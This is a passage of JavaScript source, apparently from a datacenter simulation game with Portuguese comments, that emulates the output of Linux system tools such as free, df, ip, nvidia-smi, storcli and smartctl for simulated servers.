      '  Virtualization:         ' + (amd ? 'AMD-V' : 'VT-x'),
      'NUMA:                     ',
      '  NUMA node(s):           ' + c.cpuCount,
      ...Array.from({ length: c.cpuCount }, (_, i) => '  NUMA node' + i + ' CPU(s):     ' + numaList(i, cpu, c.cpuCount)),
    ]);
  }
  function numaList(i, cpu, n) {
    const per = cpu.cores;
    const a = i * per, b = a + per - 1;
    if (cpu.threads === cpu.cores) return a + '-' + b;
    return a + '-' + b + ',' + (a + per * n) + '-' + (b + per * n);
  }
  function memUse(env) {
    const { state, dev, sp } = sh(env);
    const total = sp.ramGB * 0.983;
    const vmRam = U.sum(vms().ofHost(state, dev.id).filter((c) => vms().state(state, c) !== 'shut off'), (c) => c.req.ramGB);
    const used = Math.min(total * 0.98, 3.4 + vmRam);
    const cache = Math.min(total - used, 2 + (hash(dev.id) % 120) / 10);
    return { total, used, cache, free: total - used - cache, avail: total - used };
  }
  function cmdFree(env, argv) {
    const mu = memUse(env);
    const hflag = argv.some((a) => /^-[a-z]*h/.test(a));
    const g = argv.includes('-g');
    const f = (gb) => (hflag ? human(gb).replace(/([KMGT])$/, '$1i') : g ? String(Math.round(gb)) : String(Math.round(gb * 1024 * 1024)));
    env.lines(table(['', 'total', 'used', 'free', 'shared', 'buff/cache', 'available'], [
      ['Mem:', f(mu.total), f(mu.used), f(mu.free), hflag ? '5.0Mi' : '5120', f(mu.cache), f(mu.avail)],
      ['Swap:', f(8), hflag ? '0B' : '0', f(8)],
    ], ['l', 'r', 'r', 'r', 'r', 'r', 'r'], 4));
  }
  function cmdDf(env, argv) {
    const { state, dev } = sh(env);
    const u = diskUsage(state, dev);
    const mu = memUse(env);
    const hflag = argv.some((a) => /^-[a-z]*h/.test(a));
    const f = (gb) => (hflag ? human(gb) : String(Math.round(gb * 1024 * 1024)));
    const pct = (a, b) => (b ? Math.ceil((100 * a) / b) : 0) + '%';
    const L = layout(dev);
    const typ = argv.some((a) => /^-[a-z]*T/.test(a));
    const boot = L.parts.find((p) => p.mnt === '/boot');
    const efi = L.parts.find((p) => p.mnt === '/boot/efi');
    const rows = [
      ['tmpfs', 'tmpfs', f(mu.total / 10), f(0.003), f(mu.total / 10), '1%', '/run'],
      [L.rootDev, L.rootFs, f(u.rootGB), f(u.used), f(Math.max(0, u.rootGB - u.used)), pct(u.used, u.rootGB), '/'],
      ['tmpfs', 'tmpfs', f(mu.total / 2), '0', f(mu.total / 2), '0%', '/dev/shm'],
      ['tmpfs', 'tmpfs', f(0.005), '0', f(0.005), '0%', '/run/lock'],
    ];
    if (boot) rows.push(['/dev/' + boot.name, boot.fs, f(boot.gb), f(boot.gb * 0.13), f(boot.gb * 0.8), '14%', '/boot']);
    rows.push(['/dev/' + efi.name, 'vfat', f(efi.gb), f(0.006), f(efi.gb - 0.006), '1%', '/boot/efi']);
    rows.push(['tmpfs', 'tmpfs', f(mu.total / 10), f(0.000004), f(mu.total / 10), '1%', '/run/user/0']);
    const head = ['Filesystem', 'Type', hflag ? 'Size' : '1K-blocks', 'Used', 'Avail', 'Use%', 'Mounted on'];
    const al = ['l', 'l', 'r', 'r', 'r', 'r', 'l'];
    const lines = typ ? table(head, rows, al, 1) : table(head.filter((x, i) => i !== 1), rows.map((r) => r.filter((x, i) => i !== 1)), al.filter((x, i) => i !== 1), 1);
    lines.forEach((l, i) => env.out(l, i === 2 && u.full ? 'err' : null));
  }
  function cmdDu(env, argv) {
    const { state, dev } = sh(env);
    const u = diskUsage(state, dev);
    const paths = argv.slice(1).filter((a) => !a.startsWith('-'));
    const target = paths[0] || '.';
    const H = (gb) => human(gb);
    const entries = {
      '/var/log/journal': u.journal, '/var/log/syslog': 0.21, '/var/log/kern.log': 0.04, '/var/log/libvirt': 0.03, '/var/log/apt': 0.001, '/var/log/auth.log': 0.002,
      '/var/lib/libvirt/images': u.images, '/var/lib/libvirt': u.images + 0.01, '/var/cache': 0.31, '/var/lib/apt': 0.12,
    };
    if (target === '/var/log/*' || target === '/var/log/' || (target === '/var/log' && argv.some((a) => a.includes('max-depth')))) {
      const rows = Object.keys(entries).filter((k) => k.startsWith('/var/log/')).map((k) => [H(entries[k]), k]);
      return env.lines(table(null, rows, ['l', 'l'], 1).map((l) => l.replace(/^(\S+)\s+/, (m, a) => pad(a, 8))));
    }
    if (target === '/var/*' || target === '/var' || target === '/var/') {
      const logs = U.sum(Object.keys(entries).filter((k) => k.startsWith('/var/log/')), (k) => entries[k]);
      const rows = [[H(0.31), '/var/cache'], [H(u.images + 0.14), '/var/lib'], [H(logs), '/var/log'], [H(0.001), '/var/tmp']];
      if (target === '/var' && !argv.some((a) => a.includes('max-depth'))) return env.out(pad(H(logs + u.images + 0.45), 8) + '/var');
      return env.lines(rows.map((r) => pad(r[0], 8) + r[1]));
    }
    if (target === '/var/log') { const logs = U.sum(Object.keys(entries).filter((k) => k.startsWith('/var/log/')), (k) => entries[k]); return env.out(pad(H(logs), 8) + '/var/log'); }
    const key = target.replace(/\/$/, '');
    if (entries[key] != null) return env.out(pad(H(entries[key]), 8) + target);
    if (key === '/var/lib/libvirt/images/*') {
      return env.lines(vms().ofHost(state, dev.id).map((c) => pad(H(c.req.storageGB * 0.62), 8) + '/var/lib/libvirt/images/' + vms().name(state, c) + '.qcow2'));
    }
    return env.err("du: cannot access '" + target + "': No such file or directory");
  }
  function cmdLsblk(env, argv) {
    const { dev, c, sp } = sh(env);
    const L = layout(dev);
    const fsMode = (argv || []).some((a) => /^-[a-z]*f/.test(a));
    const rows = [['sda', '8:0', '0', human(sp.storageGB), '0', 'disk', '', '', '']];
    L.parts.forEach((p, i) => {
      const last = i === L.parts.length - 1;
      rows.push([(last ? '└─' : '├─') + p.name, '8:' + (i + 1), '0', human(p.gb), '0', 'part', p.mnt, p.fs, p.uuid]);
      if (p.fs === 'LVM2_member') L.lvs.forEach((lv, j) => rows.push([(last ? '  ' : '│ ') + (j === L.lvs.length - 1 ? '└─' : '├─') + lv.name, '252:' + lv.dm, '0', human(lv.gb), '0', 'lvm', lv.mnt, lv.fs, lv.uuid]));
    });
    if (fsMode) env.lines(table(['NAME', 'FSTYPE', 'FSVER', 'LABEL', 'UUID', 'FSAVAIL', 'FSUSE%', 'MOUNTPOINTS'], rows.map((r) => [r[0], r[7], r[7] === 'ext4' ? '1.0' : r[7] === 'vfat' ? 'FAT32' : r[7] === 'LVM2_member' ? 'LVM2 001' : r[7] === 'swap' ? '1' : '', '', r[8], '', '', r[6]]), null, 1));
    else env.lines(table(['NAME', 'MAJ:MIN', 'RM', 'SIZE', 'RO', 'TYPE', 'MOUNTPOINTS'], rows.map((r) => r.slice(0, 7)), ['l', 'r', 'r', 'r', 'r', 'l', 'l'], 1));
    env.dim('(sda é o disco virtual ' + RAID_TYPE[c.raid] + ' da controladora ' + CONTROLLER[dev.model] + ' com ' + c.driveCount + ' discos físicos)');
  }
  function cmdIp(env, argv) {
    const { state, dev } = sh(env);
    let args = argv.slice(1);
    const brief = args.includes('-br') || args.includes('-brief');
    args = args.filter((a) => !a.startsWith('-'));
    const obj = (args[0] || '').toLowerCase();
    const ifs = ifView(state, dev);
    const anyUp = ifs.some((i) => i.up && i.cabled);
    const prim = state.ipam.ips.find((i) => i.dev === dev.id && i.role === 'primary');
    const addr = prim ? prim.address + '/' + prim.len : null;
    const bondMac = (ifs.find((i) => i.cabled) || ifs[0] || { mac: T.mac(dev.id, 'Dell') }).mac;
    const taps = vmTaps(state, dev);
    const is = (w, ...names) => names.some((n) => n.startsWith(w) && w.length > 0);
    if (!obj || is(obj, 'address', 'addr', 'a') || obj === 'link' || obj === 'l') {
      const showAddr = obj !== 'link' && obj !== 'l';
      let n = 1;
      const out = [];
      const flags = (up, extra) => '<' + (up ? 'BROADCAST,MULTICAST,' + (extra || '') + 'UP,LOWER_UP' : 'NO-CARRIER,BROADCAST,MULTICAST,' + (extra || '') + 'UP') + '>';
      if (brief) {
        const rows = [['lo', 'UNKNOWN', showAddr ? '127.0.0.1/8 ::1/128' : '00:00:00:00:00:00']];
        for (const i of ifs) rows.push([i.name, i.up ? 'UP' : 'DOWN', showAddr ? '' : i.mac]);
        rows.push(['bond0', anyUp ? 'UP' : 'DOWN', showAddr ? '' : bondMac]);
        rows.push(['br0', anyUp ? 'UP' : 'DOWN', showAddr ? (addr || '') : bondMac]);
        taps.forEach((c, k) => rows.push(['vnet' + k, 'UNKNOWN', showAddr ? '' : T.mac('tap' + c.id, 'QEMU').replace(/^52:54:00/, 'fe:54:00')]));
        const lines = table(null, rows, null, 1).map((l) => l);
        return lines.forEach((l) => env.out(l, / DOWN/.test(l) ? 'warn' : null));
      }
      out.push(n++ + ': lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000');
      out.push('    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00');
      if (showAddr) out.push('    inet 127.0.0.1/8 scope host lo', '       valid_lft forever preferred_lft forever');
      for (const i of ifs) {
        const slave = i.cabled ? 'SLAVE,' : '';
        const l = n++ + ': ' + i.name + ': ' + flags(i.up, slave) + ' mtu 9000 qdisc mq ' + (i.cabled ? 'master bond0 ' : '') + 'state ' + (i.up ? 'UP' : 'DOWN') + ' group default qlen 1000';
        out.push(i.up ? l : { t: l, c: 'warn' });
        out.push('    link/ether ' + (i.cabled ? bondMac : i.mac) + ' brd ff:ff:ff:ff:ff:ff' + (i.cabled && i.mac !== bondMac ? ' permaddr ' + i.mac : ''));
        out.push('    altname enp' + parseInt(nicInfo(dev, i.ifc).pci.split(':')[1], 16) + 's0f' + nicInfo(dev, i.ifc).pci.slice(-1));
      }
      const bl = n++ + ': bond0: ' + flags(anyUp, 'MASTER,') + ' mtu 9000 qdisc noqueue master br0 state ' + (anyUp ? 'UP' : 'DOWN') + ' group default qlen 1000';
      out.push(anyUp ? bl : { t: bl, c: 'warn' });
      out.push('    link/ether ' + bondMac + ' brd ff:ff:ff:ff:ff:ff');
      out.push(n++ + ': br0: ' + flags(anyUp) + ' mtu 9000 qdisc noqueue state ' + (anyUp ? 'UP' : 'DOWN') + ' group default qlen 1000');
      out.push('    link/ether ' + bondMac + ' brd ff:ff:ff:ff:ff:ff');
      if (showAddr && addr) out.push('    inet ' + addr + ' brd ' + addr.replace(/\.\d+\/24$/, '.255') + ' scope global br0', '       valid_lft forever preferred_lft forever');
      taps.forEach((c, k) => {
        out.push(n++ + ': vnet' + k + ': <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9000 qdisc noqueue master br0 state UNKNOWN group default qlen 1000');
        out.push('    link/ether ' + T.mac('tap' + c.id, 'QEMU').replace(/^52:54:00/, 'fe:54:00') + ' brd ff:ff:ff:ff:ff:ff');
      });
      return env.lines(out.map((x) => (typeof x === 'string' ? x : x)));
    }
    if (is(obj, 'route', 'r')) {
      if (!addr) return;
      const out = ['default via 10.0.1.1 dev br0 proto static' + (anyUp ? '' : ' linkdown'), '10.0.1.0/24 dev br0 proto kernel scope link src ' + prim.address + (anyUp ? '' : ' linkdown')];
      return env.lines(out);
    }
    if (is(obj, 'neighbour', 'neighbor', 'n')) {
      if (!anyUp) return env.out('10.0.1.1 dev br0 FAILED', 'warn');
      return env.out('10.0.1.1 dev br0 lladdr ' + T.mac('gw', 'MikroTik') + ' REACHABLE');
    }
    return env.err('Object "' + obj + '" is unknown, try "ip help".');
  }
  function cmdEthtool(env, argv) {
    const { state, dev } = sh(env);
    const name = argv.filter((a) => !a.startsWith('-'))[1];
    if (!name) return env.err('ethtool: bad command line argument(s)\nFor more information run ethtool -h');
    const i = ifView(state, dev).find((x) => x.name === name);
    if (!i) return env.err('netlink error: no device matches name (offset 24)\nnetlink error: No such device');
    const n = nicInfo(dev, i.ifc);
    if (argv.includes('-i')) return env.lines(['driver: ' + n.drv, 'version: ' + KERNEL, 'firmware-version: ' + (n.drv === 'mlx5_core' ? '26.36.1010 (DEL0000000031)' : n.drv === 'tg3' ? 'FFV22.61.8 bc 5720-v1.39' : '9.40 0x8000ecc1 1.3429.0'), 'bus-info: ' + n.pci, 'supports-statistics: yes']);
    const sfp = i.ifc.media !== 'copper';
    const port = !i.cable ? (sfp ? 'None' : 'Twisted Pair') : i.cable.type === 'dac' ? 'Direct Attach Copper' : i.cable.type === 'mmf' ? 'FIBRE' : 'Twisted Pair';
    env.lines([
      'Settings for ' + name + ':',
      '        Supported ports: [ ' + (sfp ? 'FIBRE' : 'TP') + ' ]',
      '        Supported link modes:   ' + (i.ifc.mbps >= 25000 ? '1000baseKX/Full 10000baseKR/Full 25000baseCR/Full 25000baseSR/Full' : i.ifc.mbps >= 10000 ? '1000baseX/Full 10000baseSR/Full' : '10baseT/Half 10baseT/Full 100baseT/Half 100baseT/Full 1000baseT/Full'),
      '        Speed: ' + (i.up ? i.mbps + 'Mb/s' : 'Unknown!'),
      '        Duplex: ' + (i.up ? 'Full' : 'Unknown! (255)'),
      '        Auto-negotiation: ' + (sfp ? 'off' : 'on'),
      '        Port: ' + port,
      '        PHYAD: ' + (sfp ? 0 : 1),
      '        Transceiver: internal',
      '        Supports Wake-on: ' + (sfp ? 'd' : 'g'),
      '        Current message level: 0x00000004 (4)',
      '                               link',
    ]);
    env.out('        Link detected: ' + (i.up ? 'yes' : 'no'), i.up ? 'ok' : 'err');
  }
  function cpuTemp(env) {
    const { state, dev } = sh(env);
    const inlet = (env.snap.rackInlet[dev.rackId] || 22) + (DCT.sim.incidents.activeOn(state, dev.id, 'fan_failure').length ? 8 : 0);
    return { inlet, cpu: inlet + 20 + load(env).util * 28, exhaust: inlet + 9 + load(env).util * 12 };
  }
  function cmdSensors(env) {
    const { c } = sh(env);
    const t = cpuTemp(env);
    const amd = HW.cpus[c.cpu].name.startsWith('AMD');
    const out = [];
    for (let s = 0; s < c.cpuCount; s++) {
      const v = (t.cpu + s * 1.5).toFixed(1);
      if (amd) out.push('k10temp-pci-00' + (s ? 'd3' : 'c3'), 'Adapter: PCI adapter', 'Tctl:         +' + v + '°C', '');
      else out.push('coretemp-isa-000' + s, 'Adapter: ISA adapter', 'Package id ' + s + ':  +' + v + '°C  (high = +94.0°C, crit = +104.0°C)', '');
    }
    out.push('nvme-pci-0100', 'Adapter: PCI adapter', 'Composite:    +' + (t.inlet + 14).toFixed(1) + '°C  (low  = -273.1°C, high = +84.8°C)');
    env.lines(out.map((l) => (/\+(9\d|1\d\d)\./.test(l) ? { t: l, c: 'err' } : l)));
  }

  // ---------------- GPUs (nvidia-smi / rocm-smi) ----------------
  const GPU_SMI = { l4: 'NVIDIA L4', l40s: 'NVIDIA L40S', h100p: 'NVIDIA H100 PCIe', h100: 'NVIDIA H100 80GB HBM3', h200: 'NVIDIA H200', mi300x: 'AMD Instinct MI300X' };
  const GPU_PCI = {
    l4: '3D controller: NVIDIA Corporation AD104GL [L4] (rev a1)',
    l40s: '3D controller: NVIDIA Corporation AD102GL [L40S] (rev a1)',
    h100p: '3D controller: NVIDIA Corporation GH100 [H100 PCIe] (rev a1)',
    h100: '3D controller: NVIDIA Corporation GH100 [H100 SXM5 80GB] (rev a1)',
    h200: '3D controller: NVIDIA Corporation GH100 [H200 SXM 141GB] (rev a1)',
    mi300x: 'Processing accelerators: Advanced Micro Devices, Inc. [AMD/ATI] Aqua Vanjaram [Instinct MI300X]',
  };
  const BUS8 = ['18', '2a', '3a', '5d', '9a', 'ab', 'ba', 'db'];
  const BUS4 = ['4a', '61', 'ca', 'e1'];
  const busOf = (n, i) => (n > 4 ? BUS8 : BUS4)[i % 8];
  /** Estado de cada GPU do host: dona, falha, uso, consumo e temperatura. */
  function gpuInfo(env) {
    const { state, dev, c } = sh(env);
    if (!c || !c.gpu || !c.gpuCount) return null;
    const g = HW.gpus[c.gpu];
    const owners = DCT.sim.customers.gpuMap(state, dev);
    const failed = new Map(DCT.sim.incidents.activeOn(state, dev.id, 'gpu_failure').map((i) => [i.gpu, i]));
    const inlet = env.snap.rackInlet[dev.rackId] || 22;
    const dlc = !!EQ[dev.model].dlc;
    const list = [];
    for (let i = 0; i < c.gpuCount; i++) {
      const cid = owners[i];
      const ct = cid && state.contracts.find((x) => x.id === cid);
      const run = ct && vms().state(state, ct) === 'running';
      const jit = (hash(state.time.hour + '-' + i + dev.id) % 100) / 100;
      const util = !run ? 0 : ct.type === 'ai_training' ? 0.93 + jit * 0.07 : ct.type === 'ai_inference' ? 0.35 + jit * 0.5 : 0.2 + jit * 0.4;
      const memMiB = Math.round(g.memGB * 1019.5);
      list.push({
        i, bus: busOf(c.gpuCount, i), ct, run, util,
        inc: failed.get(i) || null,
        memMiB, memUsed: run ? Math.round(memMiB * (ct.type === 'ai_training' ? 0.97 : 0.55 + jit * 0.3)) : 0,
        watts: Math.round(g.tdp * (0.1 + 0.88 * util)),
        temp: Math.round(inlet + (dlc ? 6 : 10) + util * (dlc ? 22 : 38)),
      });
    }
    return { g, list, gpu: c.gpu };
  }
  const notFound = (env, cmd, pkg) => env.lines(["Command '" + cmd + "' not found, but can be installed with:", '', 'apt install ' + pkg]);
  function cmdNvidiaSmi(env, argv) {
    const info = gpuInfo(env);
    if (!info || info.gpu === 'mi300x') return notFound(env, 'nvidia-smi', 'nvidia-utils-550-server');
    const { state, dev } = env;
    const { g, list } = info;
    const iIdx = argv.indexOf('-i');
    const pick = iIdx > 0 ? Number(argv[iIdx + 1]) : null;
    if (argv.includes('-r') || argv.includes('--gpu-reset')) {
      if (pick == null || !list[pick]) return env.err('Os GPUs a resetar devem ser especificados com -i <índice>.');
      const x = list[pick];
      const busId = '00000000:' + x.bus.toUpperCase() + ':00.0';
      if (x.inc) {
        const ok = !x.inc.resetTried && hash(x.inc.id) % 3 === 0;
        x.inc.resetTried = true;
        if (!ok) return env.lines([{ t: 'Unable to reset GPU ' + busId + ': Unknown Error', c: 'err' }, { t: '(a GPU não voltou ao barramento: precisa de troca — abra o incidente e chame o técnico)', c: 'dim' }]);
        DCT.sim.incidents.resolve(state, x.inc, 'GPU ' + pick + ' de ' + dev.name + ' voltou ao barramento após nvidia-smi -r.');
        return env.lines(['GPU ' + busId + ' was successfully reset.', 'All done.']);
      }
      if (x.run) return env.lines([{ t: 'GPU ' + busId + ' is currently in use by another process.', c: 'err' }, '', '1 device is currently being used by one or more other processes (e.g., Fabric Manager, CUDA application, graphics application such as an X server, or a monitoring application such as another instance of nvidia-smi). Please first kill all processes using this device and all compute applications running in the system.']);
      return env.lines(['GPU ' + busId + ' was successfully reset.', 'All done.']);
    }
    if (argv.includes('-L')) return env.lines(list.map((x) => x.inc ? { t: 'Unable to determine the device handle for GPU' + '0000:' + x.bus.toUpperCase() + ':00.0: Unknown Error', c: 'err' } : 'GPU ' + x.i + ': ' + GPU_SMI[info.gpu] + ' (UUID: GPU-' + T.code('gpu' + dev.id + x.i, 8, '0123456789abcdef') + '-' + T.code('g2' + dev.id + x.i, 4, '0123456789abcdef') + '-' + T.code('g3' + dev.id + x.i, 4, '0123456789abcdef') + '-' + T.code('g4' + dev.id + x.i, 12, '0123456789abcdef') + ')'));
    const c = env.now();
    const bar = '+-----------------------------------------+------------------------+----------------------+';
    const out = [];
    for (const x of list) if (x.inc) out.push({ t: 'Unable to determine the device handle for GPU' + '0000:' + x.bus.toUpperCase() + ':00.0: Unknown Error', c: 'err' });
    out.push(T.linuxDate(c),
      '+-----------------------------------------------------------------------------------------+',
      '| NVIDIA-SMI 550.90.07              Driver Version: 550.90.07      CUDA Version: 12.4     |',
      bar,
      '| GPU  Name                 Persistence-M | Bus-Id          Disp.A | Volatile Uncorr. ECC |',
      '| Fan  Temp   Perf          Pwr:Usage/Cap |           Memory-Usage | GPU-Util  Compute M. |',
      '|                                         |                        |               MIG M. |',
      '|=========================================+========================+======================|');
    for (const x of list) {
      const bus = '00000000:' + x.bus.toUpperCase() + ':00.0';
      if (x.inc) {
        out.push({ t: '|' + lpad(x.i, 4) + '  ' + pad(GPU_SMI[info.gpu], 25) + '      On  |   ' + bus + ' Off |                 ERR! |', c: 'err' });
        out.push({ t: '| ERR!  ERR! ERR!             ERR! / ERR! |       ERR! /     ERR! |    ERR!      ERR! |', c: 'err' });
        out.push({ t: '|                                         |                        |                 ERR! |', c: 'err' });
      } else {
        out.push('|' + lpad(x.i, 4) + '  ' + pad(GPU_SMI[info.gpu], 25) + '      On  |   ' + bus + ' Off |                    0 |');
        out.push({ t: '| N/A  ' + lpad(x.temp + 'C', 4) + '    P0  ' + lpad(x.watts + 'W', 14) + ' / ' + lpad(g.tdp + 'W', 5) + ' |' + lpad(x.memUsed + 'MiB', 11) + ' / ' + lpad(x.memMiB + 'MiB', 9) + ' |' + lpad(Math.round(x.util * 100) + '%', 8) + '      Default |', c: x.temp >= 85 ? 'err' : null });
        out.push('|                                         |                        |             Disabled |');
      }
      out.push(bar);
    }
    out.push('', '+-----------------------------------------------------------------------------------------+',
      '| Processes:                                                                              |',
      '|  GPU   GI   CI        PID   Type   Process name                              GPU Memory |',
      '|        ID   ID                                                               Usage      |',
      '|=========================================================================================|');
    const procs = list.filter((x) => x.run && !x.inc);
    if (!procs.length) out.push('|  No running processes found                                                             |');
    for (const x of procs) out.push('|' + lpad(x.i, 5) + '   N/A  N/A ' + lpad(2200 + hash(x.ct.id) % 900, 10) + '      C   ' + pad('qemu-system-x86_64 (' + vms().name(state, x.ct) + ')', 40) + lpad(x.memUsed + 'MiB', 11) + ' |');
    out.push('+-----------------------------------------------------------------------------------------+');
    env.lines(out);
  }
  function cmdRocmSmi(env) {
    const info = gpuInfo(env);
    if (!info || info.gpu !== 'mi300x') return notFound(env, 'rocm-smi', 'rocm-smi');
    const { list, g } = info;
    const W = 122;
    const title = (t) => { const n = W - t.length - 2; return '='.repeat(Math.floor(n / 2)) + ' ' + t + ' ' + '='.repeat(Math.ceil(n / 2)); };
    const out = [title('ROCm System Management Interface'), title('Concise Info'),
      'Device  Node  IDs              Temp        Power     Partitions          SCLK     MCLK    Fan  Perf  PwrCap  VRAM%  GPU%',
      '              (DID,     GUID)  (Junction)  (Socket)  (Mem, Compute, ID)', '='.repeat(W)];
    for (const x of list) {
      if (x.inc) { out.push({ t: pad(String(x.i), 8) + pad(String(x.i + 2), 6) + 'N/A               N/A         N/A       N/A                 N/A      N/A     N/A  N/A   N/A     N/A    N/A', c: 'err' }); continue; }
      out.push(pad(String(x.i), 8) + pad(String(x.i + 2), 6) + pad('0x74a1,   ' + (10000 + hash('guid' + x.i + env.dev.id) % 50000), 17) + pad(x.temp.toFixed(1) + '°C', 12) + pad(x.watts.toFixed(1) + 'W', 10) + pad('NPS1, SPX, 0', 20) + pad(Math.round(131 + x.util * 1969) + 'Mhz', 9) + pad('1300Mhz', 8) + '0%   auto  ' + pad(g.tdp.toFixed(1) + 'W', 8) + pad(Math.round(100 * x.memUsed / x.memMiB) + '%', 7) + Math.round(x.util * 100) + '%');
    }
    out.push('='.repeat(W), title('End of ROCm SMI Log'));
    env.lines(out);
  }

  // ---------------- MegaRAID (storcli / perccli) ----------------
  function cmdStorcli(env, argv) {
    const { state, dev, c, sp } = sh(env);
    const args = argv.slice(1).join(' ').toLowerCase();
    const drv = HW.drives[c.drive];
    const dm = DRIVE_MODEL[c.drive];
    const E = eid(dev);
    const ds = diskSlots(state, dev);
    const tool = argv[0].replace(/64$/, '');
    const head = [
      'CLI Version = 007.2807.0000.0000 Dec 22, 2023',
      'Operating system = Linux ' + KERNEL,
      'Controller = 0',
      'Status = Success',
      'Description = None',
      '',
    ];
    const pdSize = (gb) => (gb * 0.931).toFixed(3) + ' ' + (gb >= 1000 ? 'GB' : 'GB');
    const pdRows = ds.slots.map((st, i) => [E + ':' + i, String(i), st, st === 'UBad' ? '-' : '0', drv.gb >= 1000 ? (drv.gb * 0.931 / 1024).toFixed(3) + ' TB' : pdSize(drv.gb), drv.iface, drv.media, 'N', 'N', '512B', dm.model.replace(/^(SAMSUNG|KINGSTON|SEAGATE) /, ''), 'U', '-']);
    const pdTable = () => {
      const lines = table(['EID:Slt', 'DID', 'State', 'DG', 'Size', 'Intf', 'Med', 'SED', 'PI', 'SeSz', 'Model', 'Sp', 'Type'], pdRows, ['l', 'r', 'l', 'r', 'r', 'l', 'l', 'l', 'l', 'l', 'l', 'l', 'l'], 1);
      const bar = '-'.repeat(lines[0].length);
      return [bar, lines[0], bar].concat(lines.slice(1)).concat([bar]);
    };
    const vdState = ds.vd;
    const raidName = RAID_TYPE[c.raid];
    const vdTable = () => {
      if (c.raid === 'none') return ['(sem disco virtual: discos em modo JBOD)'];
      const size = sp.storageGB >= 1000 ? (sp.storageGB * 0.931 / 1024).toFixed(3) + ' TB' : (sp.storageGB * 0.931).toFixed(3) + ' GB';
      const lines = table(['DG/VD', 'TYPE', 'State', 'Access', 'Consist', 'Cache', 'Cac', 'sCC', 'Size', 'Name'], [['0/239', raidName, vdState, vdState === 'OfLn' ? '-' : 'RW', vdState === 'Optl' ? 'Yes' : 'No', 'RWBD', '-', 'ON', size, 'Virtual Disk 0']], null, 1);
      const bar = '-'.repeat(lines[0].length);
      return [bar, lines[0], bar, lines[1], bar];
    };
    const color = (l) => (/\b(UBad|OfLn|Dgrd)\b/.test(l) ? { t: l, c: 'err' } : /\b(Rbld|Rec)\b/.test(l) ? { t: l, c: 'warn' } : l);
    const legend = ['', 'EID=Enclosure Device ID|Slt=Slot No|DID=Device ID|DG=DriveGroup', 'Onln=Online|Offln=Offline|UBad=Unconfigured Bad|Rbld=Rebuild|Optl=Optimal|Dgrd=Degraded|OfLn=OffLine|Rec=Recovery'];
    if (!args || args === 'show' || args === 'show ctrlcount') {
      return env.lines(['CLI Version = 007.2807.0000.0000 Dec 22, 2023', 'Status Code = 0', 'Status = Success', 'Description = None', '', 'Number of Controllers = 1', 'Host Name = ' + T.hostName(dev), 'Operating System  = Linux ' + KERNEL]);
    }
    if (/^\/c0\s+show(\s+all)?$/.test(args)) {
      env.lines(head.concat([
        'Product Name = ' + CONTROLLER[dev.model],
        'Serial Number = ' + T.code('ctl' + dev.id, 10, '0123456789ABCDEF'),
        'SAS Address =  5' + T.code('sas' + dev.id, 15, '0123456789abcdef'),
        'PCI Address = 00:65:00:00',
        'FW Package Build = 52.26.0-5179',
        'Driver Name = megaraid_sas',
        'Driver Version = 07.727.03.00-rc1',
        'Controller Status = Optimal',
        '',
        'Virtual Drives = ' + (c.raid === 'none' ? 0 : 1),
        '',
        'VD LIST :',
        '=======',
        '',
      ]));
      env.lines(vdTable().map(color));
      env.lines(['', 'Physical Drives = ' + c.driveCount, '', 'PD LIST :', '=======', '']);
      env.lines(pdTable().map(color));
      return env.lines(legend, 'dim');
    }
    if (/^\/c0\/v(all|0)\s+show/.test(args)) {
      env.lines(head.concat(['', 'Virtual Drives :', '==============', '']));
      env.lines(vdTable().map(color));
      return env.lines(legend, 'dim');
    }
    const rb = args.match(/^\/c0\/e(all|\d+)\/s(all|\d+)\s+show\s+rebuild/);
    if (rb) {
      env.lines(head);
      const rows = ds.slots.map((st, i) => {
        if (st !== 'Rbld') return ['/c0/e' + E + '/s' + i, '-', 'Not in progress', '-'];
        const inc = ds.incs[i];
        const total = Math.max(1, inc.rebuildEndsAt - inc.rebuildStartedAt);
        const done = Math.min(99, Math.floor((100 * (state.time.hour - inc.rebuildStartedAt + (env.session.secs / 3600))) / total));
        return ['/c0/e' + E + '/s' + i, String(done), 'In progress', U.fmtDuration(inc.rebuildEndsAt - state.time.hour).replace('d', ' Days').replace('h', ' Hours')];
      });
      const lines = table(['Drive-ID', 'Progress%', 'Status', 'Estimated Time Left'], rows, null, 1);
      const bar = '-'.repeat(lines[0].length);
      return env.lines([bar, lines[0], bar].concat(lines.slice(1)).concat([bar]).map(color));
    }
    if (/^\/c0\/e(all|\d+)\/s(all|\d+)\s+show/.test(args)) {
      env.lines(head.concat(['', 'Drive Information :', '=================', '']));
      const sl = args.match(/\/s(\d+)/);
      if (sl) pdRows.splice(0, pdRows.length, ...pdRows.filter((r) => r[1] === sl[1]));
      return env.lines(pdTable().map(color));
    }
    return env.lines(['CLI Version = 007.2807.0000.0000 Dec 22, 2023', 'Status = Failure', 'Description = Syntax error, use ' + tool + '64 help'], 'err');
  }

  // ---------------- smartctl ----------------
  function cmdSmartctl(env, argv) {
    const { state, dev, c } = sh(env);
    const args = argv.slice(1);
    const head = ['smartctl 7.4 2023-08-01 r5530 [x86_64-linux-' + KERNEL + '] (local build)', 'Copyright (C) 2002-23, Bruce Allen, Christian Franke, www.smartmontools.org', ''];
    if (args.includes('--scan')) {
      const lines = ['/dev/sda -d scsi # /dev/sda, SCSI device'];
      for (let i = 0; i < c.driveCount; i++) lines.push('/dev/bus/0 -d megaraid,' + i + ' # /dev/bus/0 [megaraid_disk_' + z2(i) + '], SCSI device');
      return env.lines(lines);
    }
    const di = args.indexOf('-d');
    const dtype = di >= 0 ? args[di + 1] || '' : (args.find((a) => a.startsWith('--device=')) || '').slice(9);
    const m = dtype.match(/megaraid,(\d+)/);
    if (!m) {
      return env.lines(head.concat(['Smartctl open device: /dev/sda failed: DELL or MegaRaid controller, please try adding \'-d megaraid,N\'']), 'err');
    }
    const n = +m[1];
    if (n >= c.driveCount) return env.lines(head.concat(['Smartctl open device: /dev/sda [megaraid_disk_' + z2(n) + '] failed: INQUIRY failed']), 'err');
    const drv = HW.drives[c.drive];
    const dm = DRIVE_MODEL[c.drive];
    const st = diskSlots(state, dev).slots[n];
    const bad = st === 'UBad';
    const hours = Math.max(0, dev.ageHours || 0) + 120;
    const temp = Math.round(cpuTemp(env).inlet + 11);
    const sn = dm.sn + T.code('d' + dev.id + n, 14 - dm.sn.length, '0123456789ABCDEFGHJKLMNPRSTVWXYZ');
    const out = head.concat(['=== START OF INFORMATION SECTION ===']);
    if (drv.iface === 'NVMe') {
